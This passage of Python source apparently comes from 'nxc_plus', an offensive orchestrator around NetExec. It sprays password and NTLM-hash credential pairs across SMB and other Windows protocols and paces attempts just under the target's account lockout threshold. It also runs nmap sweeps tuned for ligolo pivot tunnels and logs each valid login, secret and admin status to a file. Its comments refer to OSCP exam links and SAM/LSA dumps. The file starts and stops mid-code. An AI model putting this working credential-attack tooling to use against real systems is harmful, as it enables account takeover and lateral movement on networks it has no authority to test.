    return [p for p in protos if p in open_set]


# ─── Credential / script file output ───────────────────────────────────
CREDS_HEADER = (
    "# nxc3 valid credentials\n"
    "# target\tprotocol\tscope\tdomain\tuser\tauth_type\tsecret\tprivilege\ttimestamp\n"
)

def append_creds(path: str, result: TargetResult) -> None:
    if not result.successes: return
    is_new = not os.path.exists(path)
    now    = datetime.now().isoformat(timespec="seconds")
    with open(path, "a") as f:
        if is_new: f.write(CREDS_HEADER)
        for s in result.successes:
            f.write("\t".join([
                result.real_ip or result.target,
                s.protocol, s.scope,
                s.domain or "-", s.user,
                s.auth_type.value, s.secret,
                "admin" if s.is_admin else "user",
                now,
            ]) + "\n")


# ─── Orchestrator ──────────────────────────────────────────────────────
class NxcPlus:
    def __init__(self, *, targets, users, passwords, hashes, kerberos,
                 protocols, log_file, creds_file, json_out, save_file, script_file,
                 workers, target_workers, quiet, verbose, debug, no_port_probe, extra_hash,
                 spray, spray_delay, auto_enum, timeout_skip, deleg=True, matrix=False,
                 domain=None, notify=True, force_tunnel=False, no_ad=False,
                 no_calibrate=False, deep=False, nmap_depth_explicit=False,
                 nmap=True, nmap_full=True, nmap_top=1000, nmap_rate=5000,
                 nmap_timeout=300, nmap_portlist=""):
        self.nmap_portlist = nmap_portlist
        self.nmap         = nmap
        self.nmap_full    = nmap_full
        self.nmap_top     = nmap_top
        self.nmap_rate    = nmap_rate
        self.nmap_timeout = nmap_timeout
        self.targets      = targets
        self.users        = users
        self.passwords    = passwords
        self.hashes       = hashes
        self.kerberos     = kerberos
        self.protocols    = protocols
        self.log_file     = log_file
        self.creds_file   = creds_file
        self.json_out     = json_out
        self.save_file    = save_file
        self.script_file  = script_file
        self.workers      = workers
        self.target_workers = max(1, target_workers)
        self.quiet        = quiet
        self.verbose      = verbose
        self.debug        = debug
        self.no_port_probe = no_port_probe
        self.extra_hash   = extra_hash
        self.spray        = spray
        self.spray_delay  = spray_delay
        self.matrix       = matrix
        self.auto_enum    = auto_enum
        self.timeout_skip = timeout_skip
        self.deleg        = deleg
        self.domain       = domain
        self.no_ad        = no_ad
        self._auto_no_ad  = False    # set when tun0 (exam VPN) auto-skips the lockout check
        self.force_tunnel = force_tunnel
        self.no_calibrate = no_calibrate
        self.deep         = deep                     # --deep: full all-ports everywhere
        self._nmap_depth_explicit = nmap_depth_explicit  # user set --quick/--nmap-top/--ports
        self._spray_full_on_hit   = False            # (kept for callers) spray no longer upgrades hits to -p-
        self._spray_nmap_hits_only = False           # spray default: nmap only the hosts a cred landed on
        self._skew_cache: dict[str, int | None] = {}  # host -> clock skew in seconds (SMB2 negotiate)

        # Set by the lockout pre-flight when the policy forces a 1-attempt-per-
        # account-per-round spray (threshold so low that hitting every open AD
        # protocol in one round would risk the account).
        self._spray_single_proto = False
        self._primary_proto      = "smb"
        # Lockout state. _user_spray_delay is the floor the user asked for (auto
        # tuning never goes below it). _policy_known flips true once we've read a
        # real policy — if the pre-flight had to guess, the first valid cred mid
        # spray triggers a re-read so we can relax (or tighten) the pacing.
        self._user_spray_delay   = spray_delay
        self._policy_known       = False
        self._policy_attempts    = 0
        # True once a *real* lockout is pacing the spray (threshold > 0, or the
        # policy was unreadable so we assume one). Stays False on OSCP links
        # (tun0 / pivot) and when the policy says no lockout, so the no-lockout
        # paths — reuse fan-out included — run unthrottled.
        self._lockout_active     = False
        # One shared, cached discovery pass (host -> open nxc protocols). The
        # calibration, the lockout pre-flight and the spray all read it, so a
        # lossy tunnel can't make them disagree about which hosts are up.
        self._alive: dict[str, list[str]] | None = None
        # Desktop popup on every hit, so you know it's working without watching
        # the terminal. On only when asked for, a notify-send is on PATH, and a
        # display is attached (headless/SSH-no-X gets nothing, silently).
        self.notify = bool(notify) and shutil.which("notify-send") is not None \
            and bool(os.environ.get("DISPLAY") or os.environ.get("WAYLAND_DISPLAY"))

        self.creds = self._build_creds()
        # No creds = pure recon mode (discover + nmap only, no auth testing)
        self.recon_only = not self.creds

        self._stop        = threading.Event()
        self._procs_lock  = threading.Lock()
        self._procs: set[subprocess.Popen] = set()
        self._progress_lock = threading.Lock()
        self._done = self._total = self._scan_done = 0
        self._hits = 0                   # live tally of protocol hits, shown in the bar
        self._notified: set[str] = set() # dedupe key per popup (ip:user:admin)
        self._scan_total = len(targets)
        self._current_proto = ""
        self._overall_noun  = "hosts"    # relabelled per mode (spray: rounds)
        self._current_noun  = "protos"   # relabelled per mode (spray: ips)
        self.identity_lock = threading.Lock()
        self._reuse_pivots: list = []
        self._spin_frames = "⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏"
        self._spin_i = 0
        self._scan_start = 0.0
        self._phase = ""                 # what's happening now (module/proto label)
        self._hb_run = threading.Event()
        self._hb_pause = threading.Event()   # set => silence spinner during spray-delay countdown
        self._hb_thread: threading.Thread | None = None
        self._nmap_pool = ThreadPoolExecutor(max_workers=max(1, self.target_workers))
        # One nmap per host, shared across spray rounds and target workers.
        # Without this, _run_spray's R rounds × T targets issued R·T full scans
        # against the same T hosts. The Future is submitted once, then every
        # later caller awaits the same result. See _scan_target.
        self._nmap_futures: dict[str, Future] = {}
        self._nmap_futures_lock = threading.Lock()

    def _build_creds(self) -> list[Cred]:
        if self.kerberos:
            return [Cred(u, "", AuthType.KERBEROS) for u in self.users]
        pairs: list[Cred] = []
        pairs += [Cred(u, p, AuthType.PASSWORD) for u in self.users for p in self.passwords]
        pairs += [Cred(u, h, AuthType.HASH)     for u in self.users for h in self.hashes]
        return pairs

    def cancel(self) -> None:
        self._stop.set()
        with self._procs_lock:
            for proc in list(self._procs):
                try: proc.terminate()
                except OSError: pass

    # ── progress ──────────────────────────────────────────────────────
    @staticmethod
    def _bar(done: int, total: int, width: int) -> str:
        if total <= 0: return "░" * width
        filled = int(width * done / total)
        return "█" * filled + "░" * (width - filled)

    @staticmethod
    def _fmt_dur(secs: float) -> str:
        secs = int(secs)
        if secs < 60: return f"{secs}s"
        m, s = divmod(secs, 60)
        if m < 60: return f"{m}m {s:02d}s"
        h, m = divmod(m, 60)
        return f"{h}h {m:02d}m"

    def _redraw(self) -> None:
        spin = self._spin_frames[self._spin_i % len(self._spin_frames)]
        overall = ""
        if self._scan_total > 1:
            ob = self._bar(self._scan_done, self._scan_total, 20)
            overall = f"{DIM}{ob}{RESET} {self._scan_done}/{self._scan_total} {self._overall_noun}"
        current = ""
        phase = self._phase or self._current_proto
        if self._total > 0:
            tb = self._bar(self._done, self._total, 15)
            label = f"  {phase}" if phase else ""
            current = (f"  {DIM}│{RESET}  {DIM}{tb} "
                       f"{self._done}/{self._total} {self._current_noun}{label}{RESET}")
        elif phase:
            current = f"  {DIM}│{RESET} {phase}"
        # live hit tally — ticks up the instant a login lands, so the bar itself
        # proves work is happening even when no host has finished yet.
        hits = ""
        if self._hits:
            hits = f"  {GREEN}· {self._hits} hit{'s' if self._hits != 1 else ''}{RESET}"
        # elapsed timer — when a host takes ages, this keeps climbing so it's
        # obvious work is still happening and nothing is hung. Once a host has
        # finished we can also estimate what's left (wall-clock, parallelism
        # already baked into the rate).
        elapsed = eta = ""
        if self._scan_start:
            el = time.time() - self._scan_start
            if el >= 3:
                elapsed = f"  {DIM}· {self._fmt_dur(el)}{RESET}"
            if self._scan_total > 1 and self._scan_done >= 1:
                rem = (el / self._scan_done) * (self._scan_total - self._scan_done)
                if rem >= 1:
                    eta = f"  {DIM}· ~{self._fmt_dur(rem)} left{RESET}"
        if not overall and not current and not self._hb_run.is_set():
            return
        sys.stderr.write(f"\r\033[K  {CYAN}{spin}{RESET} {overall}{current}{hits}{elapsed}{eta}  ")
        sys.stderr.flush()

    def _heartbeat(self) -> None:
        """Keep the spinner turning while a host is being worked, even during a
        long blocking nxc call (SAM/LSA dump, module), so it never looks frozen."""
        if self.quiet or not sys.stderr.isatty():
            return
        while self._hb_run.is_set() and not self._stop.is_set():
            if not self._hb_pause.is_set():
                with self._progress_lock:
                    self._spin_i += 1
                    self._redraw()
            time.sleep(0.4)

    def _start_heartbeat(self) -> None:
        if self.quiet or not sys.stderr.isatty() or self._hb_run.is_set():
            return
        self._scan_start = time.time()
        self._hb_run.set()
        self._hb_thread = threading.Thread(target=self._heartbeat, daemon=True)
        self._hb_thread.start()

    def _stop_heartbeat(self) -> None:
        self._hb_run.clear()
        if self._hb_thread:
            self._hb_thread.join(timeout=1)
            self._hb_thread = None
        self._clear_progress()

    def _tick(self, n: int = 1) -> None:
        with self._progress_lock:
            self._done += n; self._redraw()

    def _clear_progress(self) -> None:
        sys.stderr.write("\r\033[K"); sys.stderr.flush()

    def _spin_nmap(self, future, ip: str) -> None:
        """Show a spinner while the background nmap scan finishes, so it doesn't
        look frozen after the fast nxc protocol pass."""
        if self.quiet or not sys.stderr.isatty():
            return
        frames = "⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏"
        i = 0
        scope = (f"port {self.nmap_portlist}" if self.nmap_portlist
                 else "all 65535 ports" if self.nmap_full else f"top {self.nmap_top} ports")
        if self._link_tunneled(ip):
            scope += " · via tunnel, gentler timing"
        while not future.done() and not self._stop.is_set():
            with self._progress_lock:
                sys.stderr.write(
                    f"\r\033[K  {CYAN}[*]{RESET} {frames[i % len(frames)]} "
                    f"nmap service scan {ip} ({scope}) — this is the slow part, hang on…")
                sys.stderr.flush()
            time.sleep(0.15); i += 1
        self._clear_progress()

    def _notify_hit(self, host: str, ip: str, user: str,
                    label: str, is_admin: bool) -> None:
        """Fire a desktop popup the moment a login works, deduped so the same
        account on the same host pops once for a login and once if it turns out
        to be admin. Fire-and-forget in a daemon thread; a broken notify-send
        never touches the scan."""
        if not self.notify:
            return
        key = f"{ip}:{user}:{int(is_admin)}"
        with self._progress_lock:
            if key in self._notified:
                return
            self._notified.add(key)
        where = host or ip
        title = f"nxc_plus — {'ADMIN' if is_admin else 'hit'} on {where}"
        body = f"{user}   {label}\n{ip}"

        def _send() -> None:
            try:
                subprocess.run(
                    ["notify-send", "-a", "nxc_plus",
                     "-u", "critical" if is_admin else "normal", title, body],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=5)
            except (OSError, subprocess.SubprocessError):
                pass
        threading.Thread(target=_send, daemon=True).start()

    def _notify_done(self, results: list) -> None:
        """One popup at the end: how many hosts gave access, so a long run that
        found nothing still tells you it finished."""
        if not self.notify:
            return
        won = [r for r in results if getattr(r, "successes", None)]
        creds = sum(len(r.successes) for r in won)
        body = (f"{creds} login(s) on {len(won)} host(s)" if won
                else "no valid logins")
        def _send() -> None:
            try:
                subprocess.run(
                    ["notify-send", "-a", "nxc_plus",
                     "-u", "normal", "nxc_plus — scan complete", body],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=5)
            except (OSError, subprocess.SubprocessError):
                pass
        threading.Thread(target=_send, daemon=True).start()

    def _say(self, proto, ip, port, host, marker, msg, block_key: str = "") -> None:
        with self._progress_lock:
            self._clear_progress()
            self._redraw()

    # ── subprocess ────────────────────────────────────────────────────
    def _run_proc(self, cmd: list[str], timeout: float) -> tuple[str,str,bool]:
        if self._stop.is_set(): raise InterruptedError()
        try:
            proc = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                                    stderr=subprocess.PIPE, text=True)
        except FileNotFoundError as exc:
            return "", f"executable not found: {exc.filename}", False
        with self._procs_lock: self._procs.add(proc)
        try:
            try:
                out, err = proc.communicate(timeout=timeout)
                return out or "", err or "", False
            except subprocess.TimeoutExpired:
                proc.kill()
                try: proc.communicate(timeout=2)
                except subprocess.TimeoutExpired: pass
                return "", "", True
        finally:
            with self._procs_lock: self._procs.discard(proc)

    def _nxc_cmd(self, proto, target, cred, local_auth) -> list[str]:
        cmd = ["nxc", proto, target, "-u", cred.user]
        if cred.is_kerberos: cmd.append("--use-kcache")
        elif cred.is_hash:   cmd.extend(["-H", cred.secret])
        else:                cmd.extend(["-p", cred.secret])
        if self.domain and not local_auth and proto not in NO_SCOPE_FLAGS:
            cmd.extend(["-d", self.domain])
        if local_auth and proto not in NO_SCOPE_FLAGS:
            cmd.append("--local-auth")
        cmd.extend(["--timeout", str(NETEXEC_TIMEOUT), "--log", self.log_file])
        return cmd

    @staticmethod
    def _parse_nmap_grep(text: str) -> dict[int, tuple[str, str]]:
        """Parse nmap -oG 'Ports:' lines -> {port: (service, version)}."""
        out: dict[int, tuple[str, str]] = {}
        for line in text.splitlines():
            if "Ports:" not in line:
                continue
            seg = line.split("Ports:", 1)[1]
            for item in seg.split(","):
                parts = item.strip().split("/")
                if len(parts) >= 5 and parts[1] == "open" and parts[2] == "tcp":
                    try: port = int(parts[0])
                    except ValueError: continue
                    name = parts[4] or "?"
                    ver  = (parts[6] if len(parts) > 6 else "").strip()
                    out[port] = (name, ver)
        return out

    @staticmethod
    def _tunneled(ip: str) -> bool:
        """True when the kernel routes to ip through a PIVOT tunnel - ligolo,
        tun1+, tap, wg, ppp - but NOT the exam VPN on tun0 and NOT a direct
        LAN interface. A pivot tunnel adds latency and packet loss, so nmap
        there needs gentler timing and retries than a fast local scan."""
        dev, _ = _route_to(ip)
        return _is_pivot_dev(dev)

    def _link_tunneled(self, ip: str) -> bool:
        """Route detection, OR'd with --tunnel which forces the gentle path for
        every target (a double-pivot the route table can't see as lossy)."""
        return getattr(self, "force_tunnel", False) or self._tunneled(ip)

    def _probe_kw(self) -> dict:
        """TCP-probe options tuned to the link: over a pivot tunnel, retry and
        wait longer so a dropped SYN doesn't make a live host/port look closed
        (which was reporting '0 open ports' / 'no port to measure' on good DCs)."""
        sample = self.targets[0] if self.targets else None
        if self.force_tunnel or (sample is not None and self._tunneled(sample)):
            return {"timeout": 3.0, "retries": 3}
        return {}

    def _live_hosts(self) -> dict[str, list[str]]:
        """Discover, ONCE, which targets answer on an nxc-protocol port and what
        is open. Cached and shared by the calibration, the lockout pre-flight and
        the spray, so a lossy tunnel can't make them disagree (calibration saying
        'no port' while the spray finds the host alive). Tunnel-tolerant probe."""
        if self._alive is not None:
            return self._alive
        if self.no_port_probe:
            self._alive = {t: list(self.protocols) for t in self.targets}
            return self._alive
        targets = list(self.targets)
        pk = self._probe_kw()
        to, rt = pk.get("timeout", PORT_PROBE_TIMEOUT), pk.get("retries", 1)
        if getattr(self, "verbose", False):
            how = " (tunnel: retrying probes)" if rt > 1 else ""
            print_info("[*]", f"discovering live hosts among {len(targets)} target(s){how} ...")
        conc = min(len(targets), max(self.workers, 40)) or 1
        alive: dict[str, list[str]] = {}
        with ThreadPoolExecutor(max_workers=conc) as pool:
            futs = {pool.submit(probe_protocols, t, self.protocols, to, rt): t
                    for t in targets}
            for f in as_completed(futs):
                if self._stop.is_set():
                    break
                t = futs[f]
                try:
                    protos = f.result()
                    if protos:
                        alive[t] = protos
                except Exception:
                    pass
        if not self.quiet:
            print_info("[*]", f"alive: {len(alive)}/{len(targets)} target(s)")
            dead = [t for t in targets if t not in alive]
            # name every dead host and why, so a 1/3 is never read as a scan
            # (the DC and MS02 behind a pivot that is not up look exactly like
            # this: the default gateway "routes" to them and nothing answers)
            if dead and len(targets) <= 16:
                print_info("[!]", "unreachable: " + ", ".join(dead[:8])
                           + (f" (+{len(dead) - 8} more)" if len(dead) > 8 else ""))
                # one short reason when they all share it (the usual case: the
                # internal hosts behind a pivot that is not up); verbose has the rest
                reasons = {self._dead_reason(t, short=True) for t in dead[:8]}
                if len(reasons) == 1 and (why := reasons.pop()):
                    print_info("[!]", f"  {why}")
                elif getattr(self, "verbose", False):
                    for t in dead[:8]:
                        print_info("[!]", f"  {t}: {self._dead_reason(t)}")
        self._alive = alive
        return alive

    def _dead_reason(self, host: str, short: bool = False) -> str:
        """Why a target gave no open nxc port, from the route the kernel would
        take to it. short=True gives the few words the summary line uses
        ("" when there is nothing worth saying beyond 'unreachable')."""
        dev, via = _route_to(host)
        if not dev:
            return "no route" if short else "no route to it from this box"
        if _iface_down(dev):
            if short:
                return f"pivot '{dev}' is down" if _is_pivot_dev(dev) else f"'{dev}' is down"
            return (f"the {'pivot tunnel' if _is_pivot_dev(dev) else 'interface'} '{dev}' "
                    f"that routes to it is DOWN - bring the pivot back up")
        try:
            private = ipaddress.ip_address(host).is_private
        except ValueError:
            private = False
        if via and not _is_pivot_dev(dev) and private and not _route_specific(host):
            if short:
                return "no route (pivot not up)"
            return (f"only the default gateway ({via} on {dev}) points at it: an internal "
                    f"subnet with no tunnel - bring the pivot (ligolo) up, or add the route, then re-run")
        if _is_pivot_dev(dev):
            if short:
                return f"no answer over pivot '{dev}'"
            return (f"routed over the pivot '{dev}' but no nxc port answered - host down, "
                    f"filtered, or the tunnel is not relaying (check the ligolo session)")
        return "" if short else f"no nxc port answered via '{dev}' - host down or filtered"

    @staticmethod
    def _ping(host: str) -> bool:
        """One ICMP echo, 2s wait. True if it replies. Used only to explain WHY
        nothing was reachable — note ICMP often doesn't traverse a pivot."""
        try:
            r = subprocess.run(["ping", "-c", "1", "-W", "2", host],
                               capture_output=True, timeout=5)
            return r.returncode == 0
        except (OSError, subprocess.SubprocessError):
            return False

    def _unreachable_msg(self) -> str:
        """Why is nothing reachable? Diagnose instead of a generic dead-end:
        no route -> say so; a DOWN tunnel iface -> name the dropped pivot; else
        fall back to a ping and report what came back (up-but-filtered vs no
        reply), flagging that ICMP may not cross a pivot."""
        sample = self.targets[0] if self.targets else None
        if not sample:
            return "no reachable targets"
        dev, _ = _route_to(sample)
        if not dev:
            return (f"no route to {sample} — the routing table has no path to it. "
                    f"Add a route, or bring the tunnel up, and re-run.")
        if _iface_down(dev):
            kind = "pivot tunnel" if _is_pivot_dev(dev) else "interface"
            return (f"nothing reachable — the {kind} '{dev}' that routes to "
                    f"{sample} is DOWN. Bring it back up (e.g. your ligolo "
                    f"agent/relay), confirm with `ip link show {dev}`, and re-run.")
        # route exists and the iface is up, but no nxc port answered — ping to
        # tell "up but filtered" from "down", and say what happened.
        pivot = _is_pivot_dev(dev)
        if self._ping(sample):
            return (f"no nxc port answered on {sample}, but it replies to ping — "
                    f"host is UP, those ports are filtered or closed (firewall?). "
                    f"Try --ports / other protocols, or check creds.")
        note = ("  (ICMP often doesn't cross a pivot, so no reply isn't conclusive "
                "over a tunnel)" if pivot else "")
        return (f"nothing reachable — {sample} gave no open nxc port and no ping "
                f"reply via '{dev}'. Host down or fully filtered.{note}")

    @staticmethod
    def _tcp_connect_time(host: str, port: int, timeout: float) -> float | None:
        """Seconds to complete a TCP handshake, or None if it failed/timed out."""
        start = time.perf_counter()
        try:
            with socket.create_connection((host, port), timeout=timeout):
                return time.perf_counter() - start
        except (OSError, socket.timeout):
            return None

    @staticmethod
    def _p95(values: list[float]) -> float:
        s = sorted(values)
        if not s:
            return 0.0
        return s[min(len(s) - 1, int(round(0.95 * (len(s) - 1))))]

    def _resize_nmap_pool(self) -> None:
        """Calibration runs before any nmap is submitted, so it's safe to swap
        the background pool for one sized to the (possibly reduced) target count."""
        try:
            self._nmap_pool.shutdown(wait=False)
        except Exception:
            pass
        self._nmap_pool = ThreadPoolExecutor(max_workers=max(1, self.target_workers))

    def _calibrate_link(self) -> None:
        """When the scan runs over a pivot tunnel (ligolo etc.), measure how many
        concurrent connections the link actually tolerates and size the fan-out
        to it, instead of a fixed guess. Fully automatic: runs whenever a pivot
        tunnel is detected (or --tunnel forces it); no flag needed. --no-calibrate
        falls back to the fixed caps. A direct LAN or the exam VPN (tun0) is
        skipped (the pivots are the lossy links that get the big slow scans).

        workers / target_workers are tuned within their current values as a
        ceiling, so a fast link climbs back toward normal speed and a lossy one
        is throttled, but neither goes past what was asked for.
        """
        sample = self.targets[0] if self.targets else None
        tunneled = self.force_tunnel or (sample is not None and self._tunneled(sample))
        if not tunneled:
            return   # direct LAN / exam VPN: not the lossy pivot we calibrate

        def _fixed_cap(reason: str) -> None:
            self.workers        = min(self.workers, TUNNEL_WORKERS_CAP)
            self.target_workers = min(self.target_workers, TUNNEL_TARGET_CAP)
            self._resize_nmap_pool()
            if not self.quiet:
                print_info("[*]", f"tunnel: {reason} — capping at "
                                  f"{self.target_workers} targets x {self.workers} workers")

        if self.no_calibrate:
            _fixed_cap("calibration off (--no-calibrate)")
            return

        # Measure against a host the shared discovery already confirmed alive —
        # so calibration can't claim "no port" on a box the scan then reaches.
        host = port = None
        for h, protos in self._live_hosts().items():
            host = h
            port = PROTOCOL_PORTS["smb"] if "smb" in protos else PROTOCOL_PORTS[protos[0]]
            break
        if not host:
            _fixed_cap("no reachable host to measure (lossy link?)")
            return

        print_info("[*]", f"link calibration — measuring {host}:{port} over the tunnel ...")

        base = [t for t in (self._tcp_connect_time(host, port, 3.0)
                            for _ in range(CAL_BASE_SAMPLES)) if t is not None]
        if not base:
            _fixed_cap("host stopped answering")
            return
        base_rtt = sorted(base)[len(base) // 2]
        budget   = min(CAL_ABS_CEIL, max(base_rtt * CAL_LATENCY_INFLATION, CAL_LATENCY_FLOOR))
        timeout  = max(2.0, budget * 1.5)

        # Ramp concurrency; the knee is the last level that stayed fast + lossless.
        knee = 0
        for level in CAL_LEVELS:
            if self._stop.is_set():
                break
            lat: list[float] = []
            with ThreadPoolExecutor(max_workers=level) as pool:
                futs = [pool.submit(self._tcp_connect_time, host, port, timeout)
                        for _ in range(level)]
                for f in as_completed(futs):
                    try:
                        v = f.result()
                    except Exception:
                        v = None
                    if v is not None:
                        lat.append(v)
            success = len(lat) / level
            p95 = self._p95(lat) if lat else timeout
            if success >= CAL_SUCCESS_MIN and p95 <= budget:
                knee = level
            else:
                break

        if knee == 0:
            self.workers = min(self.workers, 2)
            self.target_workers = 1
            self._resize_nmap_pool()
            if not self.quiet:
                print_info("[!]", f"link calibration — lossy even at {CAL_LEVELS[0]} "
                                  f"conns (base {int(base_rtt * 1000)}ms) → 1 target x "
                                  f"{self.workers} workers")
            return

        # Split the tolerated budget into targets x workers, biased to fewer
        # targets (each target also spawns nmap + many nxc processes).
        tw = max(1, min(self.target_workers, knee // 4))
        w  = max(2, min(self.workers, knee // tw))
        before = (self.target_workers, self.workers)
        self.target_workers, self.workers = tw, w
        self._resize_nmap_pool()
        if not self.quiet:
            print_info("[+]", f"link calibration — base {int(base_rtt * 1000)}ms, safe "
                              f"concurrency ~{knee} → {tw} targets x {w} workers "
                              f"(was {before[0]} x {before[1]})")

    def _nmap_scan(self, ip: str, full: bool | None = None) -> list[tuple[int, str, str]]:
        """Service scan. Default: all 65535 TCP ports in two stages (find the
        open ones fast, then -sV only those). --quick / --nmap-top: the top-N
        ports, also in two stages (never -sV across N ports blind).

        full overrides the configured depth for one call: True forces the full
        all-ports scan (spray upgrades a hit host to this), None uses the run's
        settings.

        Through a pivot tunnel (ligolo) the link is lossy, so switch to -T3
        with retries and drop --min-rate (a forced send floor just bleeds
        packets over a tunnel). Direct-LAN targets keep the fast -T4 path.
        """
        use_portlist = self.nmap_portlist if full is None else ""
        use_full     = self.nmap_full if full is None else full
        tunneled = self._link_tunneled(ip)
        # A hit host's upgrade to all 65535 ports is for a direct link: 65k SYNs
        # through a pivot tunnel drop the tunnel itself. Over a tunnel the hit
        # host keeps the bounded top-N sweep unless --deep asked for everything.
        if full and tunneled and not self.deep:
            use_full = False
        # Direct link: a full -p- SYN sweep is cheap, so upgrade the bounded top-N
        # default to the two-stage all-ports scan there — no non-standard port
        # slips through. A lossy tunnel keeps top-N (a hit host still forces full
        # via full=True); an explicit --quick/--nmap-top is respected.
        if (full is None and not use_portlist and not use_full and not tunneled
                and not getattr(self, "_nmap_depth_explicit", False)):
            use_full = True
        timing = ["-T3", "--max-retries", "2"] if tunneled else ["-T4"]
        # --min-rate only on a direct LAN with a bounded sweep: it forces a
        # send floor that drops packets over a tunnel, and is already unsafe
        # on a wide direct scan.
        def with_rate(cmd, allow_rate):
            if allow_rate and not tunneled:
                i = cmd.index("-oG")  # insert flags before the output flags
                cmd[i-1:i-1] = ["--min-rate", str(self.nmap_rate)]
            return cmd
        if use_portlist:
            # --ports: service-scan exactly the ports asked for
            c = ["nmap", "-Pn", "--open", "-sV", "-p", use_portlist, *timing, ip, "-oG", "-"]
            so, _, t = self._run_proc(c, self.nmap_timeout)
            if t: return []
            svc = self._parse_nmap_grep(so)
        elif use_full:
            c1 = with_rate(["nmap", "-Pn", "--open", "-p-", *timing, ip, "-oG", "-"], True)
            so1, _, t1 = self._run_proc(c1, self.nmap_timeout)
            if t1: return []
            ports = sorted(self._parse_nmap_grep(so1).keys())
            if not ports: return []
            c2 = ["nmap", "-Pn", "-sV", "-p", ",".join(map(str, ports)), *timing, ip, "-oG", "-"]
            so2, _, t2 = self._run_proc(c2, self.nmap_timeout)
            svc = self._parse_nmap_grep(so2 if not t2 else so1)
        else:
            # Bounded top-N depth - a lossy pivot tunnel, or an explicit
            # --quick / --nmap-top on a direct link. Two-stage like the full
            # path: a cheap --open sweep of the top-N ports finds what is
            # listening, then -sV probes ONLY those. Never version-probe N
            # ports blind - over a tunnel a wide -sV --top-ports sweep has to
            # send-and-wait per port and bleeds packets (tcpwrapped rows,
            # missing ports), which is exactly what a deep top-30000 did hit.
            # The bare find-open sweep safely takes --min-rate on a direct link
            # at any depth (same as the -p- path); the -sV stage runs on a
            # short known-open list, so it never needs a floor.
            c1 = with_rate(["nmap", "-Pn", "--open", "--top-ports", str(self.nmap_top),
                            *timing, ip, "-oG", "-"], True)
            so1, _, t1 = self._run_proc(c1, self.nmap_timeout)
            if t1: return []
            ports = sorted(self._parse_nmap_grep(so1).keys())
            if not ports: return []
            c2 = ["nmap", "-Pn", "-sV", "-p", ",".join(map(str, ports)), *timing, ip, "-oG", "-"]
            so2, _, t2 = self._run_proc(c2, self.nmap_timeout)
            svc = self._parse_nmap_grep(so2 if not t2 else so1)
        return [(p, svc[p][0], svc[p][1]) for p in sorted(svc)]

    # ── scan one (protocol, scope) ─────────────────────────────────────
    def _run_nxc_probe(self, cmd: list[str], tunneled: bool) -> tuple[str, str, bool]:
        """Run one nxc probe. Over a pivot tunnel, retry once on timeout: a
        single dropped packet must not lose the cred that actually works -
        and with it the host's shares, interface enum and pivot subnet. On a
        direct link a timeout is a real dead port, so don't double the wait."""
        stdout, stderr, timed_out = self._run_proc(cmd, SUBPROCESS_TIMEOUT)
        if timed_out and tunneled and not self._stop.is_set():
            stdout, stderr, timed_out = self._run_proc(cmd, SUBPROCESS_TIMEOUT)
        return stdout, stderr, timed_out

    def _scan_protocol(self, proto, target, local_auth,
                       shared_identity,
                       host_skip: threading.Event,
                       show_progress: bool = True
                       ) -> tuple[list[tuple[str,str]], list[Success], str]:
        lines: list[tuple[str,str]] = []
        successes: list[Success]    = []
        target_info = ""
        consecutive_timeouts = 0
        scope_label = "local" if local_auth else "domain"
        port = PROTOCOL_PORTS.get(proto, 0)
        had_output = False
        tunneled = self._link_tunneled(target)

        # These protocols have no notion of a domain, so the local pass would
        # send the exact same command as the domain pass. Run it once.
        if local_auth and proto in NO_SCOPE_FLAGS:
            return lines, successes, target_info

        for cred_idx, cred in enumerate(self.creds):
            if self._stop.is_set() or host_skip.is_set():
                break
            if cred.is_hash     and proto not in WINDOWS_PROTOS: continue
            if cred.is_kerberos and proto not in WINDOWS_PROTOS: continue

            if show_progress:
                with self._progress_lock:
                    self._current_proto = f"{proto.upper()}/{scope_label}"
                    self._redraw()

            cmd = self._nxc_cmd(proto, target, cred, local_auth)
            try:
                stdout, stderr, timed_out = self._run_nxc_probe(cmd, tunneled)
            except InterruptedError:
                break

            if timed_out:
                consecutive_timeouts += 1
                if consecutive_timeouts >= MAX_CONSECUTIVE_TIMEOUTS:
                    msg = f"{MAX_CONSECUTIVE_TIMEOUTS} consecutive timeouts — skipped"
                    lines.append(("[!]", msg))
                    with self.identity_lock:
                        live_ip = shared_identity["real_ip"] or target
                        live_host = shared_identity["hostname"] or target
                    if show_progress:
                        self._say(proto, live_ip, port, live_host, "[!]", msg, target)
                    if self.timeout_skip:
                        host_skip.set()   # tell sibling protocols to bail out too
                    break
                continue
            consecutive_timeouts = 0

            for raw in stdout.split("\n"):
                marker, msg = parse_nxc_line(raw.strip())
                if marker:
                    had_output = True

                discovered_ip = extract_ipv4(msg)
                if discovered_ip:
                    with self.identity_lock:
                        shared_identity["real_ip"] = discovered_ip

                discovered_host = extract_hostname(msg)
                if discovered_host:
                    with self.identity_lock:
                        shared_identity["hostname"] = discovered_host

                discovered_domain = extract_domain(msg)
                if discovered_domain:
                    with self.identity_lock:
                        existing = shared_identity.get("domain", "")
                        # Prefer the dotted FQDN realm; never let a short NetBIOS
                        # name overwrite a realm we've already found.
                        if "." in discovered_domain or "." not in existing:
                            shared_identity["domain"] = discovered_domain

                if marker == "[*]":
                    lines.append((marker, msg))
                    if not target_info: target_info = msg
                elif marker == "[+]":
                    sn = f" ({scope_label})" if local_auth else ""
                    lines.append((marker, msg))
                    domain, user, secret, is_admin, is_guest = parse_success_message(msg)
                    if not secret: secret = cred.secret; user = user or cred.user
                    successes.append(Success(
                        protocol=proto, local_auth=local_auth,
                        domain=domain, user=user, secret=secret,
                        auth_type=cred.auth_type,
                        is_admin=is_admin, is_guest=is_guest, raw_message=msg))
                    with self.identity_lock:
                        live_ip = shared_identity["real_ip"] or target
                        live_host = shared_identity["hostname"] or target
                    if not is_guest:
                        with self._progress_lock:
                            self._hits += 1
                        self._notify_hit(live_host, live_ip, user or cred.user,
                                         f"{proto.upper()} ({scope_label})", is_admin)
                    if show_progress:
                        self._say(proto, live_ip, port, live_host, "[+]", msg + sn, target)
                elif marker in ("[-]", "[!]"):
                    lines.append((marker, msg))

            if stderr and not stdout:
                noise = _nxc_noise(stderr)
                if noise:
                    lines.append(("[!]", f"{noise} — on {proto}, not a failed login; "
                                         f"re-run: {' '.join(cmd[:3])} ..."))
                else:
                    for raw in stderr.split("\n"):
                        if raw.strip(): lines.append(("[-]", raw.strip()))
